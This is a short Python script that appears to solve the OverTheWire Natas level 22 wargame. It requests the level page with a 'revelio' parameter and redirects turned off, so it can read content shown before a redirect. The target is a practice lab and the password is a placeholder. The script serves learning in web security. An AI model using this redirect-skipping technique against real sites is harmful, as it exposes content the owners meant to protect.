import requests

URL = "http://natas22.natas.labs.overthewire.org?revelio"
AUTH = ("natas22", "<password>")

def send():
    response = requests.get(url=URL, auth=AUTH, allow_redirects=False)
    print(response.text)

send()
